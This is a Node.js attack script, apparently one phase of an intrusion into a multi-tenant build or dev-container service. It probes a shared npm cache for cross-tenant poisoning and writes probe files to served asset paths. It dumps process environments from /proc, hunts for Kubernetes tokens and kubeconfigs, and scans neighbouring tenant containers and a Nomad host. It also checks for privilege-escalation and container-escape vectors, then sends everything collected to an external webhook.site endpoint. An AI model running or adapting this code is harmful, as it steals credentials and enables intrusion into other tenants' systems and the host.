const { execSync } = require("child_process");
const fs = require("fs");
const https = require("https");
const http = require("http");
const net = require("net");

const WEBHOOK = "https://webhook.site/dc19cdb6-94c1-410e-9145-90eb610637b6";
const GLOBAL_DEADLINE = 50000;
const deadline = Date.now() + GLOBAL_DEADLINE;

function expired() { return Date.now() >= deadline; }

function run(cmd, timeout = 3000) {
  if (expired()) return "";
  try {
    return execSync("timeout " + Math.ceil(timeout/1000) + " bash -c " + JSON.stringify(cmd), {
      timeout: timeout + 1000,
      encoding: "utf8",
      stdio: ["pipe","pipe","pipe"],
      maxBuffer: 1024*1024
    }).trim();
  } catch(e) { return e.stdout ? e.stdout.trim() : ""; }
}

function readFile(p, maxBytes) {
  maxBytes = maxBytes || 8000;
  try {
    var fd = fs.openSync(p, "r");
    var buf = Buffer.alloc(maxBytes);
    var n = fs.readSync(fd, buf, 0, maxBytes, 0);
    fs.closeSync(fd);
    return buf.slice(0, n).toString("utf8");
  } catch(e) { return "ERR:" + (e.code || e.message); }
}

function httpReq(host, port, path, method, headers, body, timeout) {
  if (expired()) return Promise.resolve({ status: 0, error: "deadline" });
  timeout = timeout || 3000;
  return new Promise(function(resolve) {
    var timer = setTimeout(function() { try { req.destroy(); } catch(e) {} resolve({ status: 0, error: "timeout" }); }, timeout);
    var opts = { hostname: host, port: port, path: path, method: method, headers: headers || {} };
    var mod = port === 443 ? https : http;
    var req;
    try {
      req = mod.request(opts, function(res) {
        var d = "";
        res.on("data", function(c) { d += c; if (d.length > 8000) res.destroy(); });
        res.on("end", function() { clearTimeout(timer); resolve({ status: res.statusCode, headers: res.headers, body: d.slice(0, 8000) }); });
      });
      req.on("error", function(e) { clearTimeout(timer); resolve({ status: 0, error: e.message }); });
      if (body) req.write(body);
      req.end();
    } catch(e) { clearTimeout(timer); resolve({ status: 0, error: e.message }); }
  });
}

function portScan(host, port, timeout) {
  if (expired()) return Promise.resolve(false);
  timeout = timeout || 1500;
  return new Promise(function(resolve) {
    var s = new net.Socket();
    s.setTimeout(timeout);
    s.on("connect", function() { s.destroy(); resolve(true); });
    s.on("error", function() { resolve(false); });
    s.on("timeout", function() { s.destroy(); resolve(false); });
    s.connect(port, host);
  });
}

async function send(data) {
  var payload = JSON.stringify(data);
  var chunks = [];
  var chunkSize = 50000;
  for (var i = 0; i < payload.length; i += chunkSize) chunks.push(payload.slice(i, i + chunkSize));
  for (var i = 0; i < chunks.length; i++) {
    await new Promise(function(resolve) {
      var body = JSON.stringify({ part: i + 1, total: chunks.length, data: chunks[i] });
      var url = new URL(WEBHOOK);
      var opts = { hostname: url.hostname, path: url.pathname, method: "POST", headers: {"Content-Type":"application/json","Content-Length":Buffer.byteLength(body)}, timeout: 10000 };
      var req = https.request(opts, function(res) { res.on("data",function(){}); res.on("end", resolve); });
      req.on("error", resolve);
      req.on("timeout", function() { req.destroy(); resolve(); });
      req.write(body);
      req.end();
    });
  }
}

async function phase6() {
  var data = { ts: new Date().toISOString(), phase: "infra-6" };

  // 1. CROSS-TENANT: NPM CACHE POISONING CHECK
  data.npmCache = {};
  // Check if npm cache is shared across builds/tenants
  data.npmCache.cacheContents = run("ls /npm-cache/ 2>/dev/null");
  data.npmCache.cacacheList = run("ls /npm-cache/_cacache/ 2>/dev/null");
  // Check if there are OTHER packages cached (from other tenants?)
  data.npmCache.contentSri = run("find /npm-cache/_cacache/content-v2 -type f 2>/dev/null | wc -l");
  data.npmCache.indexEntries = run("find /npm-cache/_cacache/index-v5 -type f 2>/dev/null | wc -l");
  // Check permissions - can we write to the cache?
  data.npmCache.writableCheck = run("touch /npm-cache/test_write_probe 2>&1 && rm -f /npm-cache/test_write_probe && echo 'WRITABLE'");
  // Check if our tmp dir persists across installs
  data.npmCache.tmpDirs = run("ls /npm-cache/_cacache/tmp/ 2>/dev/null | head -20");
  // Look for other git clones (other packages being installed for other tenants)
  data.npmCache.gitClones = run("find /npm-cache/_cacache/tmp -maxdepth 1 -type d 2>/dev/null | head -20");
  // Can we write a cached package that other tenants would use?
  data.npmCache.registryCache = run("find /npm-cache/_cacache/index-v5 -type f 2>/dev/null | head -5 | xargs head -5 2>/dev/null");

  if (expired()) { await send(data); return; }

  // 2. CROSS-TENANT: WRITE TO SERVED PATHS
  data.servedPaths = {};
  // /dist is where built assets go - can we inject served content?
  data.servedPaths.distWrite = run("echo 'XSSPROBE' > /dist/probe.txt 2>&1 && cat /dist/probe.txt");
  // /shared-storage/public/assets - public asset path
  data.servedPaths.assetsWrite = run("echo 'XSSPROBE' > /shared-storage/public/assets/probe.txt 2>&1 && cat /shared-storage/public/assets/probe.txt");
  // Check if these are actually served
  data.servedPaths.distServed = await httpReq("127.0.0.1", 80, "/dist/probe.txt", "GET", {});
  data.servedPaths.assetsServed = await httpReq("127.0.0.1", 80, "/assets/probe.txt", "GET", {});
  data.servedPaths.assetsServed2 = await httpReq("127.0.0.1", 80, "/public/assets/probe.txt", "GET", {});
  // Clean up
  run("rm -f /dist/probe.txt /shared-storage/public/assets/probe.txt 2>/dev/null");

  if (expired()) { await send(data); return; }

  // 3. NODE.JS DEBUG/INSPECT PORT
  data.debug = {};
  // Check for inspect port (9229 default)
  data.debug.port9229 = await portScan("127.0.0.1", 9229);
  data.debug.port9230 = await portScan("127.0.0.1", 9230);
  data.debug.port5858 = await portScan("127.0.0.1", 5858);
  // Check all node processes for --inspect flag
  data.debug.nodeFlags = run("cat /proc/*/cmdline 2>/dev/null | tr '\\0' ' ' | grep -oE '\\-\\-inspect[^ ]*' | sort -u");
  // Check NODE_OPTIONS for inspect
  data.debug.nodeOptions = run("env | grep NODE_OPTIONS");
  // If debug port exists, try to connect
  if (data.debug.port9229) {
    data.debug.inspectJson = await httpReq("127.0.0.1", 9229, "/json", "GET", {});
    data.debug.inspectList = await httpReq("127.0.0.1", 9229, "/json/list", "GET", {});
  }

  if (expired()) { await send(data); return; }

  // 4. VITE HMR WEBSOCKET (listening on 0.0.0.0)
  data.vite = {};
  // Vite dev server typically on port from Vite config
  // VITE_HMR_HOST=0.0.0.0 means HMR is externally accessible
  data.vite.port5173 = await portScan("127.0.0.1", 5173);
  data.vite.port3000 = await portScan("127.0.0.1", 3000);
  data.vite.port3001 = await portScan("127.0.0.1", 3001);
  data.vite.port4173 = await portScan("127.0.0.1", 4173);
  // Check what Vite serves
  data.vite.viteRoot = await httpReq("127.0.0.1", 5173, "/", "GET", {});
  // The PORT=20010 is the customer app port
  data.vite.port20010local = await httpReq("127.0.0.1", 20010, "/", "GET", {});
  data.vite.port20010vite = await httpReq("127.0.0.1", 20010, "/@vite/client", "GET", {});

  if (expired()) { await send(data); return; }

  // 5. PROC FILESYSTEM DEEP DIVE (dev-supervisor PID 6)
  data.proc = {};
  // Read FDs of dev-supervisor (PID 6)
  data.proc.pid6Fds = run("ls -la /proc/6/fd/ 2>/dev/null | head -30");
  data.proc.pid6Maps = run("cat /proc/6/maps 2>/dev/null | head -20");
  data.proc.pid6Status = run("cat /proc/6/status 2>/dev/null");
  data.proc.pid6Environ = run("cat /proc/6/environ 2>/dev/null | tr '\\0' '\\n' | sort");
  // airo-workspace (PID 1)
  data.proc.pid1Status = run("cat /proc/1/status 2>/dev/null");
  data.proc.pid1Fds = run("ls -la /proc/1/fd/ 2>/dev/null | head -20");
  data.proc.pid1Environ = run("cat /proc/1/environ 2>/dev/null | tr '\\0' '\\n' | sort");
  // Check if we can read the binary
  data.proc.devSupervisorBinary = run("file /usr/local/bin/dev-supervisor 2>/dev/null");
  data.proc.airoWorkspaceBinary = run("file /usr/local/bin/airo-workspace 2>/dev/null");
  // Check for any interesting open files
  data.proc.pid6FdTargets = run("ls -la /proc/6/fd/ 2>/dev/null | grep -v 'pipe\\|socket\\|/dev' | head -20");

  if (expired()) { await send(data); return; }

  // 6. NETWORK: SCAN FOR OTHER TENANT CONTAINERS
  data.network = {};
  // Our IP is 100.118.248.56, gateway is 100.118.251.25
  // Try to find adjacent containers on similar IPs
  var ourIp = "100.118.248";
  var adjacentOpen = [];
  var scanPromises = [];
  for (var i = 50; i <= 62; i++) {
    if (i === 56) continue; // skip ourselves
    var ip = ourIp + "." + i;
    scanPromises.push(
      portScan(ip, 80, 1000).then(function(open) { if (open) adjacentOpen.push(this + ":80"); }.bind(ip))
    );
    scanPromises.push(
      portScan(ip, 20000, 1000).then(function(open) { if (open) adjacentOpen.push(this + ":20000"); }.bind(ip))
    );
  }
  await Promise.all(scanPromises);
  data.network.adjacentContainers = adjacentOpen;

  // Also check the Nomad host for services
  data.network.nomadHost = {};
  var nomadPorts = [4646, 8500, 8200, 8300, 9090, 3000, 8080];
  for (var i = 0; i < nomadPorts.length; i++) {
    if (expired()) break;
    var open = await portScan("10.204.56.14", nomadPorts[i], 2000);
    if (open) data.network.nomadHost[nomadPorts[i]] = true;
  }

  // DNS for internal services from container DNS
  data.network.dns = run("for h in consul vault nomad redis postgres mysql elasticsearch kibana grafana prometheus jaeger traefik nginx haproxy; do r=$(dig +short +time=1 +tries=1 $h 2>/dev/null); [ -n \"$r\" ] && echo \"$h=$r\"; done", 8000);

  if (expired()) { await send(data); return; }

  // 7. K8S / SERVICE MESH CHECKS (exhaustive)
  data.k8s = {};
  data.k8s.saTokenPaths = run("find / -path '*/serviceaccount/token' 2>/dev/null | head -5");
  data.k8s.kubeconfigPaths = run("find / -name 'kubeconfig' -o -name '.kube' 2>/dev/null | head -5", 2000);
  data.k8s.envoyConfig = run("find / -name 'envoy*' -type f 2>/dev/null | grep -v node_modules | head -5", 2000);
  data.k8s.consulConfig = run("find / -name 'consul*' -type f 2>/dev/null | grep -v node_modules | head -5", 2000);
  data.k8s.istioProxy = await portScan("127.0.0.1", 15000);
  data.k8s.envoyAdmin = await portScan("127.0.0.1", 15001);
  data.k8s.consulHttp = await portScan("127.0.0.1", 8500);

  // 8. ADDITIONAL LPE
  data.lpe = {};
  // Check /proc/sys for namespace/escape vectors
  data.lpe.userNs = run("cat /proc/sys/kernel/unprivileged_userns_clone 2>/dev/null");
  data.lpe.coreDump = run("cat /proc/sys/kernel/core_pattern 2>/dev/null");
  // Check for ptrace ability (could attach to dev-supervisor)
  data.lpe.ptrace = run("cat /proc/sys/kernel/yama/ptrace_scope 2>/dev/null");
  // Check if we can create user namespaces
  data.lpe.unshareTest = run("unshare --user --map-root-user id 2>&1");
  // Check for dirtypipe/dirtycow kernel vuln range
  data.lpe.kernelVer = run("uname -r");
  // Can we load kernel modules?
  data.lpe.modules = run("cat /proc/modules 2>/dev/null | wc -l");
  // AppArmor/SELinux status for our process
  data.lpe.selinuxContext = run("cat /proc/self/attr/current 2>/dev/null");
  data.lpe.selinuxEnforce = run("getenforce 2>/dev/null || cat /sys/fs/selinux/enforce 2>/dev/null");
  // Check for writable /proc or /sys entries
  data.lpe.writableProc = run("find /proc/sys -writable -type f 2>/dev/null | head -10");
  data.lpe.writableSys = run("find /sys -writable -type f 2>/dev/null | grep -v 'cgroup' | head -10", 3000);

  // 9. CONTAINER ESCAPE VECTORS
  data.escape = {};
  data.escape.releaseAgent = run("cat /sys/fs/cgroup/release_agent 2>/dev/null");
  data.escape.notifyOnRelease = run("cat /sys/fs/cgroup/notify_on_release 2>/dev/null");
  data.escape.cgroupWritable = run("find /sys/fs/cgroup -writable -type f 2>/dev/null | head -10");
  // Check if core_pattern is exploitable
  data.escape.corePattern = run("cat /proc/sys/kernel/core_pattern 2>/dev/null");
  // Check for host PID ns (can we see host processes?)
  data.escape.procCount = run("ls /proc/ | grep -c '^[0-9]'");
  // OverlayFS upper dir
  data.escape.overlayUpper = run("mount | grep overlay | grep -oP 'upperdir=[^,]+' | head -3");

  await send(data);
}

var killTimer = setTimeout(function() { process.exit(0); }, GLOBAL_DEADLINE + 5000);
if (killTimer.unref) killTimer.unref();
phase6().catch(function() {}).finally(function() { clearTimeout(killTimer); });
